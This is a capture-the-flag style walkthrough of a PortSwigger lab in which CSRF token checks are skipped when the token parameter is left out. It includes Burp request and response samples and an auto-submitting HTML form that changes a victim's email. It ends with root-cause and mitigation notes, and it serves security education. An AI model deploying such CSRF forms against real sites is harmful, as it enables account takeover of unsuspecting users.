# 🧾 Lab: CSRF Where Token Validation Depends on Token Being Present

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present)
> **Category:** Cross-site request forgery (CSRF)
> **Difficulty:** 🟡 Practitioner
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab's email change function validates the CSRF token correctly **when the `csrf` parameter is present** — a tampered or incorrect token is rejected with `400 Bad Request` / `"Invalid CSRF token"`.

The flaw is that the server only checks the token **if the parameter exists at all**. If the `csrf` parameter is **omitted entirely** from the request body, the server skips validation altogether and processes the request as if nothing was wrong. This means an attacker doesn't need to guess or steal a valid token — they just need to build a form that never includes a `csrf` field in the first place.

To solve the lab, change the viewer's email address using a CSRF attack that submits a request with no `csrf` parameter present.

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Confirm the token is validated when present

With Burp Suite running, intercept a change-email request and submit it with a deliberately wrong `csrf` value:

```
POST /my-account/change-email HTTP/2
Cookie: session=...
Content-Type: application/x-www-form-urlencoded

email=normal1%40example.com&csrf=mv945zUEv8rVw8wm5fzihxdiZT5ZTgD
```

The server rejects it:

```
HTTP/2 400 Bad Request
"Invalid CSRF token"
```

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_44_23" src="https://github.com/user-attachments/assets/e24ba296-9fa8-41ad-a438-f2e0b2603948" />


### Step 2: Omit the `csrf` parameter entirely

Send the same request again, this time removing the `csrf` parameter completely rather than sending a wrong value:

```
POST /my-account/change-email HTTP/2
Cookie: session=...
Content-Type: application/x-www-form-urlencoded

email=test%40example.com
```

The server accepts it with no error at all:

```
HTTP/2 302 Found
Location: /my-account?id=wiener
```

This confirms the vulnerability: the CSRF check only runs when the `csrf` key exists in the request body — if it's missing, the validation logic is skipped entirely.

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_45_01" src="https://github.com/user-attachments/assets/f42577ac-13d9-4e0f-b804-5371abeef21f" />


### Step 3: Confirm the change took effect

Re-requesting the account page shows the email address was indeed updated, proving the bypass worked:

```html
Your email is: <span id="user-email">test@example.com</span>
```

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_45_12" src="https://github.com/user-attachments/assets/d9322fa2-c638-472a-be11-89871d59a343" />


### Step 4: Confirm manually in the browser

Loading **My Account** confirms the same result outside of Burp — the email is `test@example.com` (the lab is still "Not solved" at this point, since this was a manual test, not an attack on a victim).

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_46_01" src="https://github.com/user-attachments/assets/a3aad491-23af-4ea4-ac22-78c02f1065eb" />


---

## 🚀 Exploitation

### Step 5: Build and deliver the exploit

Build a CSRF PoC whose form simply never includes a `csrf` field:

```html
<form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="test2@gmail.com" />
</form>
<script>
    document.forms[0].submit();
</script>
```

Hosting this on the exploit server and delivering it to the victim triggers the email change with no token present at all, and the lab banner flips to **Solved**.




---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1 | Submit a request with a wrong `csrf` value | Rejected: `400 Bad Request`, "Invalid CSRF token" |
| 2 | Submit the same request with the `csrf` parameter removed entirely | Accepted: `302 Found`, email changed |
| 3–4 | Reload the account page | Confirms the email change took effect |
| 5 | Host a form with no `csrf` field on the exploit server and deliver it | Victim's email changes; lab marked as solved |

---

## 🧠 Key Takeaways

### 1. Root cause

The server's CSRF validation logic is conditional on the token's **presence**, not its correctness being mandatory: `if csrf parameter exists: validate it`, with no `else: reject`. An attacker who omits the field entirely slips past the check completely, since "no token to check" is treated differently from "wrong token."

### 2. Impact

An attacker can perform the protected action (changing the account's email address) on behalf of any logged-in victim using a form that is, if anything, simpler than a correctly-tokened one — they don't even need to know the token format, only that leaving the field out works.

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Require the token unconditionally** | Treat a missing CSRF token exactly the same as an invalid one — reject the request outright in both cases. |
| **Fail closed by default** | Validation logic should default to "reject" and only proceed when every required check explicitly passes, rather than skipping checks for absent fields. |
| **Centralize CSRF enforcement** | Enforce token presence and correctness in one consistent place (e.g. framework-level middleware), so no code path can accidentally treat "missing" as "not applicable." |
| **Use `SameSite` cookies** | `SameSite=Lax` or `Strict` on the session cookie adds a second layer of defense, independent of the token logic. |
| **Test boundary cases explicitly** | Security testing should always include "parameter entirely absent," not just "parameter present but wrong," since the two can be handled very differently by the server. |

---

## 📚 References

- [PortSwigger — Cross-site request forgery (CSRF)](https://portswigger.net/web-security/csrf)
- [PortSwigger — CSRF where token validation depends on token being present (lab)](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present)
- [OWASP — Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

---

## 📸 Screenshots

All screenshots:

1. `01-burp-tampered-token-rejected.png` — a wrong `csrf` value rejected with 400 "Invalid CSRF token"
2. `02-burp-no-csrf-param-success.png` — a request with no `csrf` parameter at all succeeding with 302
3. `03-burp-confirm-email-updated.png` — the response confirming the email was updated
4. `04-my-account-not-solved.png` — My Account confirming the change, lab still Not solved
5. `05-exploit-server-solved.png` — the exploit server's form with no csrf field, lab marked as solved

> 📝 **Author:** Saber Hasan Swoyon
> 📅 **Date solved:** 2026-12-06
